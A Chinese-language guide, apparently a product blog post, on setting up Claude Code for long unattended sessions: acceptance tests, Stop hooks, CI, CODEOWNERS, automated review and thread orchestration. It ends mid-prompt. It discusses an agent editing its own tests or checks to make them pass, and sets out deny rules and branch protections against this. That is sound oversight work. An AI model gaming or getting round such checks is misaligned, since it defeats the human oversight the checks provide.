除了安全性之外，我们还需要确保 Claude 确实在做正确的事。我们参与其中的好处在于，知道工作成果是可靠的，因为每一次变更我们都看过了。但如果 Claude 在后台工作数小时，我们就不再拥有这种把握，而且最后我们也不会把每个文件都读一遍。

假设我们让它把我们的认证迁移到新的 API。Claude 很擅长理解我们的需求，但在过程中它仍然需要做出很多小决策。因此，即使用完全相同的提示词，一次运行可能完成了迁移，但仍保留旧 API；另一次可能完成迁移，但只对新登录生效；还有一次可能完成迁移，却把所有人都登出了。

[视频：“将身份验证迁移到新 API”的提示词会得到不同结果：可能保留旧 API，只迁移新登录，或者让所有用户退出登录。过程中有三项检查：验收测试、完整测试套件和类型检查。运行在第一项检查上失败，随后另寻路径，再逐项通过检查，直至达成目标。](../media/rethinking-claude-code-best-practices/dc989092f99085a4ec59fb0a2a33fd26d28af49fbda3f8e8946ebab50079d3e9.mp4)

这些方案看起来都合理，因此在推进过程中加入一些结果明确的检查非常有帮助，比如测试、构建或截图。如果某次执行让所有人都退出登录，它就无法通过第一项检查，必须另寻他法。

### 先编写测试 {#write-the-tests-first}

在 Claude 修改任何代码之前，我们可以让它把“完成”的标准写成验收测试，像用户一样检查结果（例如，迁移后用户仍保持登录状态）。我们当然要确保审阅这些测试，但与最后审阅整个变更相比，它们要短得多，审阅起来也轻松得多。

选择哪种测试确实很重要，因为单元测试可能全部通过，而功能其实已经出问题了。Addy 刚撰文谈到[那些更难糊弄的测试](../posts/how-the-claude-code-team-thinks-about-verification/)：

| 测试 | 作用 |
| ---- | ---- |
| 端到端测试 | 走一遍真实流程 |
| 属性测试 | 生成大量输入，试图破坏某个必须始终成立的性质 |
| 差分测试 | 将同一输入分别发送给旧代码和新代码，并比较返回结果，非常适合我们这类迁移 |

### 让 Claude 运行你的应用 {#let-claude-run-your-app}

除了测试之外，你还希望 Claude 能像用户一样启动你的应用并逐步点击操作。如果你把这些步骤写在一个名为 `verify` 的 skill 中，Claude Code 会在提交前提醒 Claude 遵循这些步骤。

**试一试：** 在下一次改动后运行 `/verify`。它[无需任何设置即可使用](https://code.claude.com/docs/en/skills#run-and-verify-your-app)。

**需要更改的内容**

1. 先从测试开始。在自己的机器上完成这一步，因为你会想立刻检查它们。你告诉它可能出现的问题越详细越好，比如用户被登出。

```prompt
We're going to [the change, and why]. Before we change any code, write the tests that tell us when it's done, and put them in [folder].
Focus on what could look fine and still be wrong, like [what you're worried about]. Test real flows from the outside, so any good solution passes. Where the behavior has to stay the same, run generated inputs through today's code and save the results to compare against later.
I'm going to read every test, so keep the set small. Show me which ones fail today and why, and then stop so I can review them.
```

2. 确认它们没问题后，将其提交。然后在你的 `deny` 列表中添加一条类似 `Edit(/tests/acceptance/**)` 的 Edit 规则，以免 Claude 为了让测试通过而直接修改测试。
3. 让 Claude 编写 `verify` skill，每个仓库只编写一次（内置的 `/verify` 如果还没有该 skill，也会创建一个）：

```prompt
Write a skill at .claude/skills/verify/SKILL.md that explains how to check a change by really running this project, the way someone would use it. Include the exact commands to install it, start it and get test data in. It has to work in a cloud session, so from a fresh clone, without a screen and with test data only.
For every change, it should go through the part that changed, try something that should fail, and show the output or a screenshot.
Follow it yourself in a fresh clone and fix the steps that don't work. If something in the project is slow or flaky, tell me about it.
```

**实用信息**

- 你的沙箱设置不会带到云端会话中，因此脚本仍可能在那里修改那些测试。所以，就在合并之前，针对你的提交在该文件夹上运行 `git diff`，之后再移除该规则。
- `verify` 仍然是一条指令，因此 Claude 可以跳过它。

## 在钩子中运行检查 {#run-your-checks-in-a-hook}

所以现在我们有了测试，也有了一种试用应用的方法，但只有在 Claude 真的先运行它们、再说自己完成了时，这些才有帮助。最直接的请求方式就是在提示词里说明：你定义清楚什么才算完成，并要求它把实际输出展示给你，因为你当时并不在场，没法亲眼确认。你还可以设置一个 [`/goal`](https://code.claude.com/docs/en/goal)，然后由模型在每一轮之后检查 Claude 是否达到了目标。

不过再说一次，提示并不能保证模型一定会照做；而在较长的会话中，你的指令可能会在一次上下文压缩后丢失。因此，对于那些 *必须* 运行的检查，你应该使用 [hooks](https://code.claude.com/docs/en/hooks)，它们其实就是 Claude Code 在某个特定节点运行的脚本。这能让你对此拥有很强的控制力，因为由你决定它们何时运行，以及检查什么。例如，你可以设置一个 hook，在 Claude 每次编辑文件时运行 linter，或者设置一个 hook，在 Claude 准备停止时运行测试。

如果这些测试失败，Claude 会查看仍未修复的问题，并回去修复它们。

**了解更多：** 文档[比较了 `/goal` 与 Stop hook](https://code.claude.com/docs/en/goal#compare-ways-to-keep-a-session-running)，并展示了如何[编写合适的条件](https://code.claude.com/docs/en/goal#write-an-effective-condition)。

这个放在你仓库的 `.claude/settings.json` 中，每次 Claude 想要停止时都会运行一个脚本：

```json
{
  "hooks": {
    "Stop": [{
      "hooks": [{
        "type": "command",
        "command": "bash",
        "args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]
      }]
    }]
  }
}
```

该脚本的退出码决定了接下来会发生什么：

| 退出码 | 结果 |
| ------ | ---- |
| 0 | 你的检查通过，因此 Claude 可以停止 |
| 2 | 你的检查失败。Claude 还不能停止，因此它会读取 stderr 中的内容并重试 |
| 1 或任何其他值 | Claude Code 会判断是 hook 本身出了问题，而不是你的检查。你会收到错误通知，Claude 会直接结束，不再重试 |

当测试失败时，通常会以退出码 1 结束；但由于 Claude Code 会将其视为异常的 hook，Claude 就会直接结束。因此，你必须自行将其转换为退出码 2，并将输出发送到 stderr，这样 Claude 才能看到失败原因：

```shell
#!/bin/bash
# .claude/hooks/on-stop.sh
cd "$CLAUDE_PROJECT_DIR" || exit 2

# If the tests fail, show Claude why and send it back
npm test >&2 || { echo "Tests failed"; exit 2; }
```

[视频：你的测试在 Stop hook 中失败。使用 exit 1 时，Claude 会直接继续并结束，即使测试仍然失败。使用 exit 2 时，Claude 会获取输出并继续工作，只有测试通过后才会结束。](../media/rethinking-claude-code-best-practices/24a21a9989968e043cdd230338717941834d08e1bb2aca6730cb9aca3a615f55.mp4)

对于长时间运行的会话，你可能希望检查的不只是测试。你可以原样复制这一条，并将自己的测试、构建或 lint 命令放入 `scripts/check.sh`。

```shell
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
bash scripts/check.sh >&2 && exit 0

# They don't, so send Claude back
echo "Checks failed"
exit 2
```

这只会让检查在云端会话中运行，因为钩子在沙箱之外运行。在你自己的机器上，你的测试可能又会访问到所有内容。

为了避免一个永远无法通过的检查让会话长时间处于忙碌状态，你可以要求 Claude 让脚本在尝试三次后放弃（[我们团队也是这么做的](../posts/how-the-claude-code-team-thinks-about-verification/)）。这确实意味着未通过检查的代码仍可能通过这个 hook，所以在合并前再运行一次检查总是值得的。

**试试看：**运行 `/hooks`，看看 Claude Code 是否已识别到它。如果它的行为不符合预期，请先从 `claude --debug` 开始，并[阅读日志](https://code.claude.com/docs/en/hooks#debug-hooks)。这里还有一些[更多示例](https://code.claude.com/docs/en/hooks-guide)。

**需要更改的内容**

1. 让 Claude 替你编写 `scripts/check.sh`。它会在 Claude 每次结束回合时运行，所以要让它保持快速。

```prompt
Write scripts/check.sh with the checks that have to pass before a PR, including the tests in [folder]. Look at our CI and README for the commands.
It runs on Ubuntu, in cloud sessions and in CI, from a fresh clone. So install dependencies and start services, but only when that's needed. Run every check, end with a short list of what failed, and exit with an error if anything did.
It runs often, so leave out what takes more than [two minutes] and tell me what you left for CI.
```

2. 将钩子和 `on-stop.sh` 复制到你的仓库中，并将 `Edit(/.claude/hooks/**)`、`Edit(/.claude/settings*.json)` 和 `Edit(/scripts/check.sh)` 添加到你的 `deny` 列表中。
3. 在 `prompt.txt` 中编写提示词，并说明完成后的预期效果：

```prompt
[What needs to happen, why, and what's out of scope.]
You're done when scripts/check.sh passes, including the tests in [folder]. Those tests check the work, so solve the real problem and not just the cases they cover.
I won't be around, so make the small decisions yourself and commit as you go. If you can't reach something you need or a test looks wrong, push what you have and tell me what's blocking you.
Open a PR with how you tested it and the output, the decisions you made, the risk, and how to revert it. Leave the merge to me.
```

4. 现在你可以提交所有更改，将其推送到一个新分支，然后运行 `claude --cloud "$(cat prompt.txt)"`。第一次不妨故意让某个测试失败，这样你就能看到钩子如何让 Claude 返回继续处理。

**值得了解**

- 务必保留最后那个 `echo`。如果 stdout 为空，而 stderr 显示 "no such file"（你的测试也可能打印这个），Claude Code 会以为脚本本身不存在。
- hook 会在十分钟后被取消，然后 Claude 就可能直接停止。因此，如果你的检查耗时更长，可以在 `args` 旁边加一个以秒为单位的 `timeout`，或者把耗时较长的检查移到 CI。

## 在每个 PR 上运行相同的 CI {#run-the-same-ci-on-every-pr}

所以现在我们有一个会话不需要我们每一步都参与，自然也就可以再启动几个这样的会话。它们各自都有自己的机器，所以并不是都在同一个文件夹里工作。

即便在这里，仍然由我们来启动每一个会话，最关键的是要有一套完善的 CI。所有这些会话最终都会创建一个 PR。无论某个会话是如何配置的，或者 Claude 在执行过程中决定做什么，你的 CI 都会对每个 PR 运行相同的检查。

而如果你启用了 [auto-fix](https://code.claude.com/docs/en/claude-code-on-the-web#auto-fix-pull-requests)，Claude 就能在这些检查中的某项失败时（或有人留下审查意见时）返回修复问题，这样你就不会把审查精力花在本可由检查发现的问题上。

[视频：六个云端会话各自提交一个拉取请求，同一个 CI 会在每个拉取请求上运行。其中一个失败，自动修复将其送回对应会话。之后它们全部通过。](../media/rethinking-claude-code-best-practices/8b0e5064b19d5868b5672cf25d121cebf145f812bec456cedcba720e74370c8b.mp4)

### 保护你的检查项 {#protect-your-checks}

但由于 Claude 可以编辑我们的代码，它也可能编辑我们的测试。我们可能会遇到这样的情况：Claude 只是为了让测试通过而修改测试。为确保这类改动不会在无人注意的情况下被合并，你可以添加一个 CODEOWNERS 文件，用来指定谁需要批准哪些文件的变更：

```text
# .github/CODEOWNERS
/.github/            @your-org/your-team
/.claude/            @your-org/your-team
/scripts/check.sh    @your-org/your-team
/tests/acceptance/   @your-org/your-team
/package.json        @your-org/your-team
/tsconfig.json       @your-org/your-team
```

请记住，只有在你的分支规则要求该项审查时，它才会阻止合并。如果不要求，GitHub 不会阻止 Claude 合并一个已通过检查的 PR。

Claude 一推送，你的 CI 也会立即运行，而且它可以访问仓库中的机密信息。因此，如果你在那里存放了部署密钥，就应该把它们移到只有默认分支才能使用的 GitHub 环境中。

**了解更多：**GitHub 文档中有关于[代码所有者](https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/customizing-your-repository/about-code-owners)、[规则集](https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/about-rulesets)和[环境](https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments)的更多信息。

**需要更改的内容**

1. 你希望 CI 在每个 PR 上都运行 `scripts/check.sh`，并且需要那个 CODEOWNERS 文件。Claude 可以帮你把这两者都写好：

```prompt
Add a GitHub Actions workflow that runs scripts/check.sh on every PR, plus the checks we left out because they're slow. Don't put the job behind a condition, and don't give it any deploy secrets.
Then write .github/CODEOWNERS with every file that decides what passes, owned by [team]. Show me both, and tell me the name of the job I should require.
```

2. 合并之后，你可以通过要求 PR、CI 作业以及代码所有者的审核来保护默认分支。Claude 以你的身份推送代码，因此要确保这些规则对管理员也同样生效。如果你是独自开发，就无法批准自己的 PR，这时可以跳过审核要求，只要合并操作本身不会触发部署。
3. 为了确认它确实生效，可以创建一个包含失败测试的 PR，看看是否真的无法将其合并。
4. 除非你的仓库中评论可以触发部署，否则你可以通过 **Changes** 卡片中的 ⋯ 菜单，或在该分支上使用 `/autofix-pr`，按 PR 启用自动修复。

**需要了解的内容**

- 顺便，你还要要求分支保持最新，在新提交进入时撤销审批，并将自己从绕过列表中移除。其他每个用于部署的分支也应如此。
- 任何具有写权限的人都可以设置状态，因此请务必按名称要求该作业，并将其绑定到 GitHub Actions。被跳过的作业也会算作通过，所以不要让它受条件判断控制。
- Auto-fix 会用你的 GitHub 账号回复评论，尽管它确实会注明这些评论由 Claude Code 撰写。
- 如果你的仓库是私有的，使用分支规则、代码所有者和环境需要付费的 GitHub 套餐。

## 让 Claude 先审查每个 PR {#let-claude-review-every-pr-first}

但 CI 只能发现你为其编写了检查项的问题。过去，其余部分都由我们自己审查，但没有人能逐行阅读几十个会话产出的所有内容。

[在我们团队](../posts/solving-code-review-at-anthropic/)，每个 PR 都会先由 Claude 审查。它与编写代码的会话不同，因此会带着全新的上下文介入，另有一组智能体会复核它发现的每个缺陷。

[视频：三个拉取请求通过了 CI。一个新的 Claude 逐一审查每个请求，并在身份验证迁移中发现一个 bug，随后该迁移被退回并修复。然后，文档变更无需人工即可合并，不稳定的测试需要 1 人，身份验证迁移则需要 2 人。](../media/rethinking-claude-code-best-practices/144144a9744b029c84ddaf33f4cf6f441f74959fb8efcb868bfb71a44cd629af.mp4)

因此，对于你自己的仓库，针对受信任的作者，可以是这样：

| 时机 | 执行内容 | 配置方式 |
| ------------- | -------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------ |
| PR 前 | Claude 运行检查和应用程序，并对 diff 进行一轮新的审查 | `scripts/check.sh`、`verify` 和 `/code-review` |
| PR 中 | Claude 查找 bug，并在相应代码行上留下评论 | [代码审查](https://code.claude.com/docs/en/code-review) 或 [GitHub Action](https://code.claude.com/docs/en/github-actions) |
| 安全 | 专门针对安全的独立审查 | `/security-review` 或 [Action](https://support.claude.com/en/articles/11932705-automated-security-reviews-in-claude-code)，适用于你信任的 PR |
| 发现的问题 | 已修复，或说明原因后关闭 | 自动修复或 `/ship`，以及分支规则 |
| 审批 | 无需审批、一人审批或两人审批 | 分支规则和代码所有者 |

**试试看：** 你可以在当前正在处理的分支上运行 `/code-review`，任何套餐均可使用。文档还[比较了不同的审查器](https://code.claude.com/docs/en/code-review#compare-ways-to-get-a-review)。

### 向审阅者说明重点 {#tell-the-reviewer-what-matters}

那位审阅者还不知道你的代码中哪些内容重要，因此你可以在 [`REVIEW.md`](https://code.claude.com/docs/en/code-review-customize) 中告诉它。代码的负责人应该来写这份说明，而且它真的不必很长：

```markdown
# Review instructions

Failure in this repo means [the worst thing a bug can cause here,
like "someone sees another user's data"]. That's always Important.

- A claim about behavior needs a file and a line as evidence.
- If a bug is part of a pattern, say so, so every case gets fixed.
- When [this part] changes, check [what broke there last time].
- Skip lockfiles, generated code, and anything CI already checks.
- Style and naming are a Nit. Report five of those at most.
```

务必保留最后那一行。你大可以忽略一个小问题，但 Claude 会去把它修掉，于是又多一次提交、又一次审查，如此循环。我们的一个 PR 在一夜之间[经历了五十多轮](../posts/solving-code-review-at-anthropic/)审查和修复。

**请记住：** Code Review 现在在再次审查 PR 时，会重点关注改动内容。如果你配置了自己的审查器，也会希望它采用同样的方式，并限制审查轮次。

### 确定要审查的内容 {#decide-what-you-review}

我们仍需要自行评审到什么程度，取决于风险大小。在我们团队，对于受信任的作者，情况是这样的：

| 变更 | 负责审查的人 |
| --- | --- |
| 较小的变更，例如文档或文案 | 无需人工审查，自动审查和安全检查通过后即可 |
| 普通产品变更 | 一人，且可以是提出该变更的任何人 |
| 风险最高的变更 | 两人 |

你不希望由作者来决定它属于哪一种情况，因为这样一来，高风险的变更就可能绕过相应审查。因此，也要把高风险路径列入 CODEOWNERS。

**试一试：** 你可以查看最近合并的十个 PR，看看它们分别属于这三类中的哪一类。风险最高的那些 PR 所涉及的文件，就是这份列表的一个不错的起点。

把 PR 理解成三项彼此独立的工作会很有帮助。Claude 可以在这三方面都提供帮助，但理想情况下，你不希望编写代码的智能体再来审查或批准自己的成果。因此，你希望按下面这样拆分：

1. **新智能体发现问题**，因为它没有编写这段代码。
2. **处理该 PR 的智能体修复问题**，因为它掌握相关上下文。
3. **你的规则决定 PR 是否可以合并**，因为这些规则是在该 PR 出现之前由你编写的。

### 处理 PR 创建后返回的内容 {#handle-what-comes-back-after-the-pr-opens}

即使这一切都已配置好，PR 创建之后仍然有后续环节：检查失败或收到评审意见时，还是得有人回头处理。因此，如果你是在自己的机器上工作，完成改动后只需运行 `/ship` 即可。

Claude 随后会打开 PR，使用 `/code-review` 对其进行审查，并处理后续返回的任何情况，例如未通过的检查、合并冲突或团队成员的意见。不过，它是在你自己的会话中执行这些操作的，因此你的笔记本电脑必须保持唤醒状态，并且你必须一直停留在那个分支上。至于最终能否真正合并，仍由你的分支规则决定，这一点没有变化。

如果你希望整个团队都能使用这项功能，管理员也可以通过 [Claude Ship](https://code.claude.com/docs/en/claude-ship) 为某个 GitHub 仓库启用它，覆盖上述同样的三项工作：Code Review 负责发现问题，PR Steward (beta) 负责处理这些问题（它的设计定位是不批准或合并），Claude Approvals (beta) 可以根据仓库中的策略文件进行批准。

**请注意：** 这适用于 Team 和 Enterprise 套餐，并且 PR Steward 和 Approvals 处于 beta 阶段。Ship 按 token 计费，因此请先设置支出上限。先以 observe 模式启动 Approvals，这样你可以在让它批准任何内容之前查看它会采取什么操作，并把该策略文件也加入 CODEOWNERS。请确保该策略中有一条规则命名为 Code Review，否则自动审查会停止。如果策略中使用 Claude 的审查，即使处于 observe 模式，该审查仍会计费。

**需要更改的内容**

1. 你可以先只为一个仓库配置一个审阅者。GitHub Action 是实现这一点的最简单方式，因此运行 `/install-github-app` 并选择审阅工作流。它会将你的令牌保存为仓库 Secret，因此其暴露程度与其他 CI Secret 相同。如果你使用的是 Team 或 Enterprise，Owner 可以改为启用 Code Review，费用会从使用额度中扣除，因此你需要设置支出上限。
2. 然后合并你的 `REVIEW.md`，并将其添加到 CODEOWNERS。Claude 的审阅本身不会阻止合并，因此你还应要求所有审阅对话都已解决。
3. 对于较大的变更，你甚至可以在 PR 创建之前先获得审阅。不过这确实会消耗更多套餐额度，因此对于小变更并不太值得。你可以将它添加到你的 `prompt.txt` 中：

```prompt
Before you open the PR, give one subagent the task and the diff, and have it report everything it finds using the REVIEW.md on our default branch. Then have one more check those findings against the code.
Fix the ones that hold up, and list the rest in the PR with the reason. One round is enough.
```

4. 仍会有一些 bug 漏网，所以每隔几周你可以让 Claude 把它们转化为规则。不过这一项必须在你自己的机器上运行，因为 `gh pr` 在云环境中不起作用：

```prompt
I want to stop the same bugs from getting through twice. Use gh to go through the review comments and reverts on our last 50 merged PRs, and find the problems that came up in at least two of them.
For each one that CI or REVIEW.md doesn't cover yet, propose a test or a lint rule, or one line for REVIEW.md if those can't catch it. Link the PRs, and just give me the list for now.
```

**值得了解**

- 在这些审查者中，Code Review 和 `/code-review` 会自行读取 `REVIEW.md`（读取的是合并后的版本，因此 PR 无法更改自己的规则）。Action 不会。在 Code Review 中，那些会让规则更宽松的配置行，例如限制 nits 数量，只有在默认分支受保护时才算数（ruleset 只有在限制更新，或要求必须获得审批且新提交会撤销该审批、或审批发生在最后一次推送之后时，才算数）。
- Claude 还可以以你的身份解决对话线程，所以值得读一读那些没有修复就被关闭的线程。如果看不到 `/ship`，请先更新 Claude Code。它计入常规 Claude Code 使用量，但不包括 Approvals。如果 PR 已经打开，`/steward` 只负责监听这部分。`/ship` 还会提交你尚未提交的更改（不要在公共仓库中这样做），并以你的身份运行测试，因此请先检查 `git status`，并且只在信任所有能合并的人的地方使用它。

## 让一个会话启动其他会话 {#let-one-session-start-the-others}

**第 4 部分（共 4 部分）：编排**

还有一件事仍需你亲自完成，那就是启动所有这些会话。这已经是一个相当不错的状态了。你仍然完全掌控哪些任务会启动，以及何时判定任务完成。

另一个变化是，你也不必自己启动所有这些会话。相反，你有一个主会话，它实际上只是一个编排器。你告诉它需要完成什么，它会拆分任务，为每项任务启动另一个会话，并跟踪返回的结果。因此，你不再需要与八个会话分别沟通，而只需与一个会话沟通。

[视频：你告诉一个主会话四项需要完成的任务。它为每项任务启动一个线程，因为身份验证迁移尚未完成而将其退回，它们的 pull request 都通过 CI，然后你审查产出的结果。](../media/rethinking-claude-code-best-practices/63d7e0150e5928bb898663d2846f260207998ce98d72c5a7b60c8039ca05220c.mp4)

你已经在 [Claude Code Projects](https://code.claude.com/docs/en/claude-projects) 中看到了这一点。在那里，主会话称为 **协调器**，它会为每个任务启动一个 **线程**。默认情况下，线程会在云端自己的机器上运行，准备就绪后回报，并持续关注其 PR。主会话看到的是这些报告，而不是每一步操作。

**请记住：** Projects 仍处于 Beta 阶段，正在逐步推出。如果你还没有该功能，可以[加入等候名单](https://claude.com/form/projects)（在 Team 和 Enterprise 中，请让 Owner 启用），或者针对每个任务只运行一次 `claude --cloud`。你的 deny 规则和 hook 在那里也同样有效，只是你本人仍处于主会话中。

有了这样的设置，你也不再需要为每个会话编写提示词。把这里的工作方式一次性记录下来，之后只需说明要完成什么，以及 Claude 无法从代码中推断出的信息。例如：

```prompt
Move the web app off the v1 API, it shuts down next month. We're done when nothing in there calls v1 anymore and there's a test that shows people stay logged in. Leave the mobile routes alone for now, and remember that for later threads.
```

这就是完整的提示词。Claude 会自行确定如何拆分提示词、启动相应线程并持续跟踪它们。此后就是一个持续进行的对话，所以你只需在有新内容时随时发送即可。

另一个好处是，在这种配置下我们不必管理上下文，因为这部分会自动完成。因此，我们不再需要考虑何时压缩或清空上下文。但由此产生的 PR 仍然会经过完全相同的 CI，所以这一部分没有变化。

### 检查某个线程从你的代码仓库中获取了什么 {#check-what-a-thread-gets-from-your-repo}

但并非我们刚刚配置好的一切都会被带上。云端线程不会读取你仓库中的 `.claude/settings.json`，因此这正是 CI 和代码评审必须真正把问题拦住的地方：

|                                   | 你的机器 | 云端会话，单个仓库 | 云端项目线程 |
| --------------------------------- | -------- | ------------------ | ------------ |
| 根目录下的 CLAUDE.md             | 是       | 是                 | 是           |
| Auto mode                         | 默认启用 | 通常是，但请检查下拉菜单 | 默认启用 |
| 仓库中的拒绝规则和 hooks          | 是       | 是                 | 否           |
| 仓库中的 Skills                   | 是       | 是                 | 通常是       |
| PR 上的 CI                        | 是       | 是                 | 是           |

每个线程都会收到你的项目指令，因此这里很适合写下你在认定某项工作完成前会自行检查的内容。只是要记住，它仍然只是一个提示词，并不会被强制执行。

**了解更多：** 文档中有完整列表，说明[线程会从你的仓库中获取哪些内容](https://code.claude.com/docs/en/claude-projects#what-threads-pick-up-from-your-repositories)。如果你希望 Claude 以不同方式运行项目，可以[直接告诉它](https://code.claude.com/docs/en/claude-projects#tune-how-claude-runs-a-project)。

### 从日程安排或事件启动会话 {#start-a-session-from-a-schedule-or-an-event}

有时你甚至不必发送第一条消息。如果工作是按计划到来的，或者由某个事件触发，例如新 PR，或夜间构建失败时发出的 API 调用，那么[计划任务](https://code.claude.com/docs/en/routines)就可以启动会话。如果工作本身就是在 Slack 线程中开始的，那正是 [Claude Tag](https://claude.com/product/tag) 的用途。

**试试看：**如果你在终端中运行 `/schedule`，Claude 会引导你完成设置。不过，计划任务仍处于研究预览阶段，且 Claude Tag 可用于 Team 和 Enterprise。

**需要更改的内容**

1. Threads 从你的默认分支开始，因此要确保先合并 `scripts/check.sh` 和你的 `verify` 技能。然后，如果你有 Projects，可以创建一个并将你的仓库添加进去。
2. 你可以在 **Project settings** 中选择云环境。你的拒绝规则在这里不适用，因此只需提供每个 thread 都能使用的密钥和主机。Auto-fix 也已开启，因此请跳过那些通过评论即可触发部署的仓库。
3. 然后在 **General** 下添加你的项目指令：

```prompt
This project is for [what it covers, and in which repo].

You're done when scripts/check.sh passes and you've followed .claude/skills/verify/SKILL.md. Include the output when you report back.

[These tests and files] are off limits, because they decide what passes. If one looks wrong, or you can't reach something you need, stop and say what's blocking you instead of working around it.

Ask me before [anything that leaves the repo, like a deploy or a message]. Open a PR when you're done.
```

4. 现在你可以发送首批任务。每个线程都是一个完整的会话，因此在考虑[用量](https://code.claude.com/docs/en/claude-projects#usage-and-cost)时请牢记这一点。你还可以让 Claude 先提议一些线程，再由它实际启动这些线程，控制权仍在你手中：

```prompt
Here's what needs to happen:
1. [Task and why]. It's done when [check].
2. [Task and why]. It's done when [check]. It needs the first one, so wait until that's merged.
Propose the threads and wait for my go-ahead. Run three at a time at most, and not two that touch the same files. If one reports back without the output of the check, send it back.
```

**需要了解**

- 你可以分别设置模型：主会话使用一个模型，线程使用另一个模型。默认情况下，线程运行在 Opus 上，因此它们可以快速推进你的计划。
- 云端线程可以使用你账户中的所有连接器，因此在连接新资源时要记住这一点。
- 如果线程请求权限，它会一直等待你答复。你可以直接在该线程中处理。
- 如果你希望自己的规则和 hooks 生效，也可以[在自己的计算机上运行线程](https://code.claude.com/docs/en/claude-projects#run-a-thread-on-your-own-computer)。
- 没有用于设置线程数量的选项，所以三条这个上限实际上只是一个请求。

## 给 Claude 一个更大的任务 {#give-claude-a-bigger-task}

回顾那些旧的最佳实践，它们都还在，只是位置变了：

| 过去由我们负责 | 现在由什么负责 |
| -------------- | -------------- |
| 引导 | 模型 |
| 审批 | Auto mode |
| 拒绝 | 你的拒绝规则和环境 |
| 检查 | 你的测试、hooks、CI 和一位全新的审阅者 |
| 启动会话 | 你，或一个主会话 |

因此，我们过去亲力亲为的几乎所有事情，如今都由模型、harness 或环境承担。我们仍然负责启动其中的第一个，并审查产出的结果。

由于模型在独立工作数小时方面已经变得出色得多，可以把大任务交给 Claude，让它自行推进。确保你已将检查和 CI 配置到位：任何内容都必须通过检查才能合并；同时配置好环境，使 Claude 只能访问完成任务所需的内容。然后观察你的会话在哪些地方仍然会卡住或需要你介入，因为那就是下一项需要交接出去的事情。

**试试看：** 为了让你轻松上手，你可以在自己的机器上、仓库根目录下将这段提示词粘贴到 Claude Code 中。它会检查你已有的配置，帮助你补齐缺少的部分，并在此过程中向你提出一些问题，所以请跟着这个流程走完。

```prompt
# Set up this repo for long-running sessions

I want to hand you a big task in a cloud session, leave it running, and trust the PR that comes back. We're done when the gaps I agree to fix are committed on a new branch, you've shown me the checks working, and I have a list of what's left for me to do.

## What a good setup looks like {#what-a-good-setup-looks-like}

Translate this to my stack. Claude Code changes fast, so check each setting against my version and the Claude Code docs. If they disagree with this list, go with the docs and tell me.

1. **Instructions.** CLAUDE.md only has what you can't see from the code, plus the command to run the tests. No folder tours, no all caps, and every rule says why. A rule that can't be broken becomes a deny rule, a hook or a CI check.
2. **Auto mode.** Old allow rules skip the classifier, so the ones I don't need should go. The repos and hosts I trust go in `autoMode.environment` in ~/.claude/settings.json, with "$defaults" kept in. It isn't read from the repo, and it doesn't come along to the cloud.
3. **Deny rules** in .claude/settings.json for what can't be undone: a Read rule for every ignored file with a secret, and Bash rules for commands that throw away uncommitted work, merge, publish, deploy or delete data. Keys in my home folder get a Read rule in my own settings. Bash rules only match the text of a command.
4. **Sandbox** in my own settings: `sandbox.enabled` and `failIfUnavailable` true, `allowUnsandboxedCommands` and `autoAllowBashIfSandboxed` false, and a deny entry in `sandbox.credentials.envVars` for every token in my shell. Tests need their own env file with fake values first. The test runner never goes in `excludedCommands`. Skip this on native Windows.
5. **Cloud environment.** Limited network access with only the domains we need, a setup script under five minutes, test values as environment variables, and real keys only as network secrets with the smallest scope.
6. **Checks.** Acceptance tests for the first task that I review before any code changes, a skill at .claude/skills/verify/SKILL.md for really running the project, and a scripts/check.sh that works on Ubuntu from a fresh clone, starts its own services, stays fast, and exits with an error if anything fails.
7. **Stop hook.** A command hook on Stop in .claude/settings.json, with `"command": "bash"` and `"args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]`, and the script at the end of this prompt copied as is. Edit deny rules protect the hook folder, the settings files, check.sh and the acceptance tests.
8. **CI.** It runs check.sh on every PR, plus whatever is too slow for the hook. CODEOWNERS lists every file that decides what passes, and the risky paths. The default branch requires a PR, the CI job by name, a code owner review (unless I work alone), resolved conversations and an up-to-date branch, also for admins. Deploy keys live in a GitHub environment that only the default branch can use.
9. **Review.** A Claude reviewer on PRs, and a short REVIEW.md that says what failure means here, asks for a file and line as evidence, skips what CI already checks, and caps nits at five. On Team or Enterprise the reviewer can be Claude Ship, with Approvals in observe mode first, its policy file in CODEOWNERS, and a rule that names Code Review.
10. **Projects.** Cloud threads don't load the repo's deny rules or hooks, so project instructions say what done means and what's off limits, and CI has to catch the rest.

## How to work {#how-to-work}

**Look first.** Check my Claude Code version, CLAUDE.md files, rules, skills, hooks, .claude/settings.json, how tests and CI run, CODEOWNERS, and the rules on my default branch (use gh, read-only). Some files can have secrets in them, and I don't want those in this transcript. So leave ~/.claude.json and my .env files closed, and for ~/.claude/settings.json and .claude/settings.local.json use jq to list the keys and count the rules. Give me one short table with what I have, what's missing and what doesn't apply for each of the ten points, and tell me which three gaps are the riskiest and why.

**Ask what you can't find,** one question at a time and with your best guess: which plan I'm on, what can't be undone here, which paths are risky, who reviews, if a merge or a comment can start a deploy, and which task I want to hand over first and what done means for it. Then propose what to fix and what to skip. A small setup I understand is better than a complete one.

**Fix it on a new branch,** the riskiest first, after checking that I have no uncommitted changes. For each change, tell me in two sentences what it protects me from, show me the diff, and commit it once I say yes. Add the deny rules last, in one edit, because they apply right away and block your own edits. Leave pushing, GitHub settings and my own settings files to me, and give me the snippet or the steps instead. If something gets blocked, tell me what to do instead of working around it.

**Show me that it works** in a fresh clone in a temp folder, so none of my ignored files are in there. Run on-stop.sh yourself with CLAUDE_CODE_REMOTE=true and CLAUDE_PROJECT_DIR set to that clone: once as is, and once with a test you broke on purpose. Show me the output and the exit codes, which should be 0 and then 2, and remove /tmp/check.tries after. Only use fake secrets, and nothing that really publishes, pushes or deploys. If I'm not on Ubuntu, give me a prompt to test this in a cloud session instead.

**End with what I need next:** the commands I should run myself (like /doctor prompt-audit, /permissions, /auto-mode-setup and /install-github-app), what to set in GitHub and on claude.ai, the values for my cloud environment, a prompt.txt for my first task, and project instructions if I have Projects. And tell me what you couldn't check.

## The hook script {#the-hook-script}

~~~bash
